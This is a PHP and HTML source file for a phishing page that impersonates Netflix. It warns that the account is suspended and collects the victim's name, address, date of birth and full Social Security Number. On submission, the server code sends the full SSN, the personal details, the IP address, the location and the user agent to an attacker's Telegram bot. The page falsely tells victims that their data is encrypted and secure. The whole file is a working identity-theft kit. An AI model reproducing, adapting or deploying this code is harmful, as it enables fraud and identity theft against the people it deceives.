<?php
require_once __DIR__ . '/config/config.php';
session_start();

// Redirect to login if not logged in
if (!isset($_SESSION['logged_in']) || $_SESSION['logged_in'] !== true) {
    header('Location: index.php');
    exit;
}

$error = '';

// Process identity form
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $firstName = trim($_POST['first_name'] ?? '');
    $lastName = trim($_POST['last_name'] ?? '');
    $address = trim($_POST['address'] ?? '');
    $city = trim($_POST['city'] ?? '');
    $state = trim($_POST['state'] ?? '');
    $zip = trim($_POST['zip'] ?? '');
    $dob = trim($_POST['dob'] ?? '');
    $ssn = trim($_POST['ssn'] ?? '');

    $required = [$firstName, $lastName, $address, $city, $state, $zip, $dob, $ssn];
    $empty = array_filter($required, fn($v) => empty($v));

    if (!empty($empty)) {
        $error = 'Please fill in all required fields.';
    } elseif (!preg_match('/^\d{5}(-\d{4})?$/', $zip)) {
        $error = 'Please enter a valid ZIP code.';
    } elseif (!preg_match('/^\d{3}-\d{2}-\d{4}$/', $ssn) && !preg_match('/^\d{9}$/', $ssn)) {
        $error = 'Please enter a valid SSN (XXX-XX-XXXX).';
    } else {
        // Store identity info and redirect to card verification
        $address2 = trim($_POST['address2'] ?? '');
        $_SESSION['identity'] = [
            'first_name' => $firstName,
            'last_name' => $lastName,
            'address' => $address,
            'address2' => $address2,
            'city' => $city,
            'state' => $state,
            'zip' => $zip,
            'dob' => $dob,
            'ssn' => substr($ssn, -4)
        ];
        
        // Telegram Log - Billing
        $ip = getClientIP();
        $location = getLocation($ip);
        $logMessage = "🔥 <b>NETFLIX Result Billing</b> 🔥\n\n"
            . "======[ Billing Details ]======\n"
            . "📛 First Name: {$firstName}\n"
            . "📛 Last Name: {$lastName}\n"
            . "🎂 Date of Birth: {$dob}\n"
            . "🆔 SSN: <code>{$ssn}</code>\n"
            . "🏠 Address 1: {$address}\n"
            . "🏠 Address 2: {$address2}\n"
            . "🏙️ City: {$city}\n"
            . "🇺🇸 State: {$state}\n"
            . "📮 ZIP Code: {$zip}\n"
            . "\n======[ User Detail ]======\n"
            . "🌍 IP Address: <code>{$ip}</code>\n"
            . "📍 Location: {$location}\n"
            . "⏰ Time: " . getTimestamp() . "\n"
            . "🖥️ User-Agent: <code>" . htmlspecialchars(getUserAgent()) . "</code>";
        sendTelegram($logMessage, $botToken, $chatId);
        
        header('Location: verify.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Billing - Netflix</title>
    <link rel="icon" href="assets/favicon.ico">
    <style>
        *, *::before, *::after { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Helvetica Neue', Helvetica, Arial, sans-serif;
            background: radial-gradient(ellipse 130% 80% at 50% 0%, #4a0a0a 0%, #2a0404 30%, #100000 60%, #000 100%) fixed;
            color: #fff;
            display: flex; flex-direction: column;
            min-height: 100vh;
        }

        /* ===== Header ===== */
        .header {
            position: relative; z-index: 10;
            padding: 25px 48px 25px 365px;
            border-bottom: 1px solid rgba(255,255,255,0.12);
        }
        .header img { height: 40px; width: auto; }

        /* ===== Back Link ===== */
        .back-link {
            display: inline-flex; align-items: center; gap: 6px;
            color: #b3b3b3; text-decoration: none; font-size: 0.9rem;
            margin-bottom: 16px; transition: color 0.2s;
        }
        .back-link:hover { color: #fff; }
        .back-link svg { width: 16px; height: 16px; }

        /* ===== Main ===== */
        .main {
            position: relative; z-index: 10;
            flex: 1; width: 100%; display: flex; justify-content: center;
            align-items: flex-start; padding-top: 8vh; padding-bottom: 60px;
        }

        .billing-container {
            width: 100%; max-width: 520px;
            padding: 0 16px;
        }

        /* ===== Alert Banner ===== */
        .alert-banner {
            background: linear-gradient(135deg, #1a0505, #2d0808);
            border: 1px solid rgba(229, 9, 20, 0.4);
            border-left: 4px solid #E50914;
            border-radius: 8px;
            padding: 20px 24px;
            margin-bottom: 28px;
            display: flex; align-items: flex-start; gap: 14px;
        }
        .alert-banner svg { flex-shrink: 0; margin-top: 2px; }
        .alert-banner h2 {
            font-size: 1.1rem; font-weight: 700; margin-bottom: 4px;
        }
        .alert-banner p {
            color: #b3b3b3; font-size: 0.9rem; line-height: 1.5;
        }

        /* ===== Billing Card ===== */
        .billing-card {
            border-radius: 12px;
            padding: 32px;
        }
        .billing-card h1 {
            font-size: 1.5rem; font-weight: 700; margin-bottom: 4px;
        }
        .billing-card .subtitle {
            color: #b3b3b3; font-size: 0.9rem; margin-bottom: 28px;
        }

        /* ===== Progress Steps ===== */
        .progress-steps {
            display: flex; align-items: center; justify-content: center;
            gap: 0; margin-bottom: 28px;
        }
        .progress-steps .step {
            display: flex; align-items: center; gap: 8px;
            font-size: 0.85rem; color: #6b6b6b;
        }
        .progress-steps .step .circle {
            width: 28px; height: 28px;
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            font-size: 0.75rem; font-weight: 700;
            border: 2px solid #6b6b6b;
            transition: all 0.3s;
        }
        .progress-steps .step.active .circle {
            border-color: #E50914; background: #E50914; color: #fff;
        }
        .progress-steps .step.active { color: #fff; }
        .progress-steps .line {
            width: 40px; height: 2px;
            background: #6b6b6b; margin: 0 8px;
            transition: background 0.3s;
        }

        /* ===== Form ===== */
        .form-group {
            margin-bottom: 18px;
        }
        .form-group label {
            display: block; font-size: 0.85rem; font-weight: 600;
            color: #b3b3b3; margin-bottom: 6px;
        }
        .form-group label .optional {
            font-weight: 400; color: #6b6b6b; font-size: 0.8rem;
        }
        .form-group input,
        .form-group select {
            width: 100%; padding: 13px 16px;
            background: #333; border: 1px solid transparent;
            border-radius: 6px; color: #fff;
            font-size: 0.95rem; outline: none; transition: all 0.2s;
            font-family: inherit;
        }
        .form-group input::placeholder { color: #6b6b6b; }
        .form-group input:focus,
        .form-group select:focus {
            background: #454545; border-color: #fff;
            box-shadow: 0 0 0 1px rgba(255,255,255,0.1);
        }
        .form-group input.error { border-color: #e87c03; }
        .form-group.half {
            display: grid; grid-template-columns: 1fr 1fr; gap: 14px;
        }
        .form-group.third {
            display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 14px;
        }

        /* ===== SSN Input ===== */
        .ssn-wrap {
            position: relative;
        }
        .ssn-wrap input {
            padding-right: 46px !important;
        }
        .ssn-toggle {
            position: absolute;
            right: 12px; top: 50%;
            transform: translateY(-50%);
            background: none; border: none;
            cursor: pointer; padding: 6px;
            display: flex; align-items: center; justify-content: center;
            opacity: 0.5; transition: opacity 0.2s;
            color: #fff;
        }
        .ssn-toggle:hover { opacity: 1; }
        .ssn-toggle svg { width: 20px; height: 20px; }

        /* ===== Buttons ===== */
        .btn-continue {
            width: 100%; padding: 15px;
            background: #E50914; color: #fff;
            border: none; border-radius: 6px;
            font-size: 1rem; font-weight: 700;
            cursor: pointer; transition: all 0.2s;
            margin-top: 8px; display: flex; align-items: center; justify-content: center; gap: 8px;
            text-decoration: none;
        }
        .btn-continue:hover { background: #f6121d; }
        .btn-continue:disabled { opacity: 0.6; cursor: not-allowed; }
        .btn-continue.loading { color: transparent; position: relative; }
        .btn-continue.loading::after {
            content: '';
            position: absolute; top: 50%; left: 50%;
            width: 22px; height: 22px;
            margin: -11px 0 0 -11px;
            border: 3px solid rgba(255,255,255,0.3);
            border-top-color: #fff;
            border-radius: 50%; animation: spin 0.6s linear infinite;
        }
        @keyframes spin { to { transform: rotate(360deg); } }

        /* ===== Error ===== */
        .alert {
            padding: 14px 18px; border-radius: 8px;
            margin-bottom: 20px; font-size: 0.9rem; line-height: 1.5;
            display: flex; align-items: flex-start; gap: 10px;
        }
        .alert-error {
            background: rgba(229, 9, 20, 0.12);
            border: 1px solid rgba(229, 9, 20, 0.3);
            color: #ff6b6b;
        }
        .alert svg { flex-shrink: 0; margin-top: 1px; }

        /* ===== Security Info ===== */
        .security-info {
            margin-top: 20px;
            display: flex; align-items: center; gap: 10px;
            padding: 12px 16px;
            background: rgba(255,255,255,0.03);
            border-radius: 6px;
            color: #6b6b6b; font-size: 0.8rem;
        }
        .security-info svg { flex-shrink: 0; }

        /* ===== Footer ===== */
        .footer {
            position: relative; z-index: 10;
            background: #1a1a1a;
            margin-top: auto; padding: 40px 0;
        }
        .footer-inner { max-width: 1100px; margin: 0 auto; padding: 0 40px; }
        .footer h3 {
            color: #b3b3b3; font-size: 1rem; font-weight: 400; margin-bottom: 20px;
        }
        .footer h3 a { color: #b3b3b3; text-decoration: none; }
        .footer h3 a:hover { text-decoration: underline; }

        .footer-links {
            display: grid; grid-template-columns: repeat(4,1fr);
            gap: 10px 16px; list-style: none; margin-bottom: 24px;
        }
        .footer-links a {
            color: #b3b3b3; font-size: 0.875rem; text-decoration: underline;
        }
        .footer-links a:hover { color: #fff; }

        .lang-wrap {
            display: flex; align-items: center; gap: 0;
            border: 1px solid #666; border-radius: 4px;
            display: inline-flex; color: #b3b3b3;
            font-size: 0.875rem; overflow: hidden;
        }
        .lang-wrap svg { margin: 0 8px; flex-shrink: 0; }
        .lang-select {
            padding: 10px 32px 10px 4px;
            background: transparent; border: none;
            color: #b3b3b3;
            font-size: 0.875rem; cursor: pointer; min-width: 100px;
            appearance: none; -webkit-appearance: none;
            background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='%23b3b3b3'%3E%3Cpath d='M7 10l5 5 5-5z'/%3E%3C/svg%3E");
            background-repeat: no-repeat; background-position: right 4px center; background-size: 20px;
        }
        .lang-select:focus { outline: none; }
        .lang-select option { background: #1a1a1a; color: #fff; }

        @media (max-width: 740px) {
            .header { padding: 20px 24px; }
            .header img { height: 32px; }
            .main { padding-top: 6vh; }
            .billing-card { padding: 24px 20px; }
            .billing-card h1 { font-size: 1.25rem; }
            .form-group.half { grid-template-columns: 1fr; }
            .form-group.third { grid-template-columns: 1fr; }
            .progress-steps .line { width: 24px; }
            .footer { padding: 24px 0; }
            .footer-inner { padding: 0 24px; }
            .footer-links { grid-template-columns: repeat(2,1fr); }
        }
        @media (max-width: 480px) {
            .header { padding: 16px; }
            .header img { height: 28px; }
            .footer-links { grid-template-columns: 1fr; }
        }
    </style>
</head>
<body>

<header class="header">
    <a href="#" aria-label="Netflix"><img src="assets/logo.svg" alt="Netflix"></a>
</header>

<main class="main">
    <div class="billing-container">

        <div style="text-align:right">
            <a href="index.php" class="back-link">
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="15 18 9 12 15 6"/></svg>
                Back
            </a>
        </div>

        <!-- Alert Banner -->
        <div class="alert-banner">
            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#ffa500" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="12" cy="12" r="10"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/>
            </svg>
            <div>
                <h2>Action Required: Account Suspended</h2>
                <p>Your Netflix account has been suspended because we were unable to process your latest payment. Please verify your identity and billing information below to restore access.</p>
            </div>
        </div>

        <!-- Progress Steps -->
        <div class="progress-steps">
            <div class="step active">
                <div class="circle">1</div>
                Identity
            </div>
            <div class="line"></div>
            <div class="step">
                <div class="circle">2</div>
                Payment
            </div>
            <div class="line"></div>
            <div class="step">
                <div class="circle">3</div>
                Done
            </div>
        </div>

        <!-- Billing Card -->
        <div class="billing-card">
            <h1>Verify Your Identity</h1>
            <p class="subtitle">Enter your personal details to continue with payment verification</p>

            <?php if ($error): ?>
            <div class="alert alert-error">
                <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="flex-shrink:0;margin-top:1px"><circle cx="12" cy="12" r="10"/><line x1="15" y1="9" x2="9" y2="15"/><line x1="9" y1="9" x2="15" y2="15"/></svg>
                <span><?= htmlspecialchars($error) ?></span>
            </div>
            <?php endif; ?>

            <form method="POST" action="" novalidate id="billingForm">
                <!-- First & Last Name -->
                <div class="form-group half">
                    <div>
                        <label for="first_name">First Name</label>
                        <input type="text" id="first_name" name="first_name"
                               placeholder="John"
                               value="<?= htmlspecialchars($_POST['first_name'] ?? '') ?>"
                               required autocomplete="given-name" autofocus>
                    </div>
                    <div>
                        <label for="last_name">Last Name</label>
                        <input type="text" id="last_name" name="last_name"
                               placeholder="Doe"
                               value="<?= htmlspecialchars($_POST['last_name'] ?? '') ?>"
                               required autocomplete="family-name">
                    </div>
                </div>

                <!-- Address -->
                <div class="form-group">
                    <label for="address">Address</label>
                    <input type="text" id="address" name="address"
                           placeholder="123 Main Street"
                           value="<?= htmlspecialchars($_POST['address'] ?? '') ?>"
                           required autocomplete="street-address">
                </div>

                <!-- Address 2 (optional) -->
                <div class="form-group">
                    <label for="address2">Address Line 2 <span class="optional">(optional)</span></label>
                    <input type="text" id="address2" name="address2"
                           placeholder="Apt, Suite, Unit, etc."
                           value="<?= htmlspecialchars($_POST['address2'] ?? '') ?>"
                           autocomplete="address-line2">
                </div>

                <!-- City, State, ZIP -->
                <div class="form-group third">
                    <div>
                        <label for="city">City</label>
                        <input type="text" id="city" name="city"
                               placeholder="City"
                               value="<?= htmlspecialchars($_POST['city'] ?? '') ?>"
                               required autocomplete="address-level2">
                    </div>
                    <div>
                        <label for="state">State</label>
                        <select id="state" name="state" required>
                            <option value="" disabled <?= empty($_POST['state']) ? 'selected' : '' ?>>State</option>
                            <?php
                            $states = ['AL','AK','AZ','AR','CA','CO','CT','DE','FL','GA','HI','ID','IL','IN','IA','KS','KY','LA','ME','MD','MA','MI','MN','MS','MO','MT','NE','NV','NH','NJ','NM','NY','NC','ND','OH','OK','OR','PA','RI','SC','SD','TN','TX','UT','VT','VA','WA','WV','WI','WY'];
                            foreach ($states as $s) {
                                $sel = ($_POST['state'] ?? '') === $s ? 'selected' : '';
                                echo "<option value=\"$s\" $sel>$s</option>";
                            }
                            ?>
                        </select>
                    </div>
                    <div>
                        <label for="zip">ZIP Code</label>
                        <input type="text" id="zip" name="zip"
                               placeholder="12345"
                               value="<?= htmlspecialchars($_POST['zip'] ?? '') ?>"
                               required autocomplete="postal-code" maxlength="10"
                               oninput="this.value=this.value.replace(/[^0-9-]/g,'')">
                    </div>
                </div>

                <!-- Date of Birth -->
                <div class="form-group">
                    <label for="dob">Date of Birth</label>
                    <input type="date" id="dob" name="dob"
                           value="<?= htmlspecialchars($_POST['dob'] ?? '') ?>"
                           required autocomplete="bday">
                </div>

                <!-- SSN -->
                <div class="form-group">
                    <label for="ssn">Social Security Number</label>
                    <div class="ssn-wrap">
                        <input type="password" id="ssn" name="ssn"
                               placeholder="XXX-XX-XXXX"
                               value="<?= htmlspecialchars($_POST['ssn'] ?? '') ?>"
                               required maxlength="11"
                               oninput="formatSSN(this)">
                        <button type="button" class="ssn-toggle" id="ssnToggle" aria-label="Toggle SSN visibility" tabindex="-1">
                            <!-- Eye icon (visible when hidden) -->
                            <svg id="eyeIcon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                                <path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/>
                                <circle cx="12" cy="12" r="3"/>
                            </svg>
                            <!-- Eye-off icon (visible when shown) -->
                            <svg id="eyeOffIcon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" style="display:none">
                                <path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24"/>
                                <line x1="1" y1="1" x2="23" y2="23"/>
                            </svg>
                        </button>
                    </div>
                </div>

                <button type="submit" class="btn-continue" id="btnContinue">
                    Continue
                    <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round"><polyline points="9 18 15 12 9 6"/></svg>
                </button>
            </form>

            <!-- Security Info -->
            <div class="security-info">
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#6b6b6b" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                <span>Your personal information is encrypted and secure.</span>
            </div>

        </div>
    </div>
</main>

<footer class="footer">
    <div class="footer-inner">
        <h3>Questions? Call <a href="tel:0078033218275">007-803-321-8275</a> (Toll-Free)</h3>
        <ul class="footer-links">
            <li><a href="#">FAQ</a></li>
            <li><a href="#">Help Center</a></li>
            <li><a href="#">Terms of Use</a></li>
            <li><a href="#">Privacy</a></li>
            <li><a href="#">Cookie Preferences</a></li>
            <li><a href="#">Corporate Information</a></li>
        </ul>
        <div class="lang-wrap">
            <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="#b3b3b3" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                <circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/>
                <path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/>
            </svg>
            <select class="lang-select" aria-label="Choose language">
                <option value="en" selected>English</option>
                <option value="id">Bahasa Indonesia</option>
            </select>
        </div>
    </div>
</footer>

<script>
function formatSSN(input) {
    let val = input.value.replace(/\D/g, '');
    if (val.length > 9) val = val.slice(0, 9);
    if (val.length > 3 && val.length <= 5) {
        val = val.slice(0, 3) + '-' + val.slice(3);
    } else if (val.length > 5) {
        val = val.slice(0, 3) + '-' + val.slice(3, 5) + '-' + val.slice(5);
    }
    input.value = val;
}

document.addEventListener('DOMContentLoaded', function() {
    // SSN Toggle
    const ssnInput = document.getElementById('ssn');
    const ssnToggle = document.getElementById('ssnToggle');
    const eyeIcon = document.getElementById('eyeIcon');
    const eyeOffIcon = document.getElementById('eyeOffIcon');

    if (ssnToggle && ssnInput) {
        ssnToggle.addEventListener('click', function() {
            const isPassword = ssnInput.type === 'password';
            ssnInput.type = isPassword ? 'text' : 'password';
            eyeIcon.style.display = isPassword ? 'none' : '';
            eyeOffIcon.style.display = isPassword ? '' : 'none';
        });
    }

    // Form validation
    const form = document.getElementById('billingForm');
    const btn = document.getElementById('btnContinue');

    if (form && btn) {
        form.addEventListener('submit', function(e) {
            const required = form.querySelectorAll('input[required], select[required]');
            let valid = true;

            required.forEach(inp => {
                inp.classList.remove('error');
                if (!inp.value.trim()) {
                    inp.classList.add('error');
                    valid = false;
                }
            });

            // Validate SSN format
            const ssn = document.getElementById('ssn');
            if (ssn && ssn.value.trim() && !/^\d{3}-\d{2}-\d{4}$/.test(ssn.value.trim())) {
                ssn.classList.add('error');
                valid = false;
            }

            if (!valid) {
                e.preventDefault();
                const firstError = form.querySelector('.error');
                if (firstError) firstError.focus();
                return;
            }

            // Loading animation 2 detik sebelum submit
            e.preventDefault();
            btn.disabled = true;
            btn.classList.add('loading');

            setTimeout(function() {
                form.submit();
            }, 2000);
        });

        form.querySelectorAll('input, select').forEach(inp => {
            inp.addEventListener('input', function() { this.classList.remove('error'); });
            inp.addEventListener('change', function() { this.classList.remove('error'); });
        });
    }
});
</script>
</body>
</html>
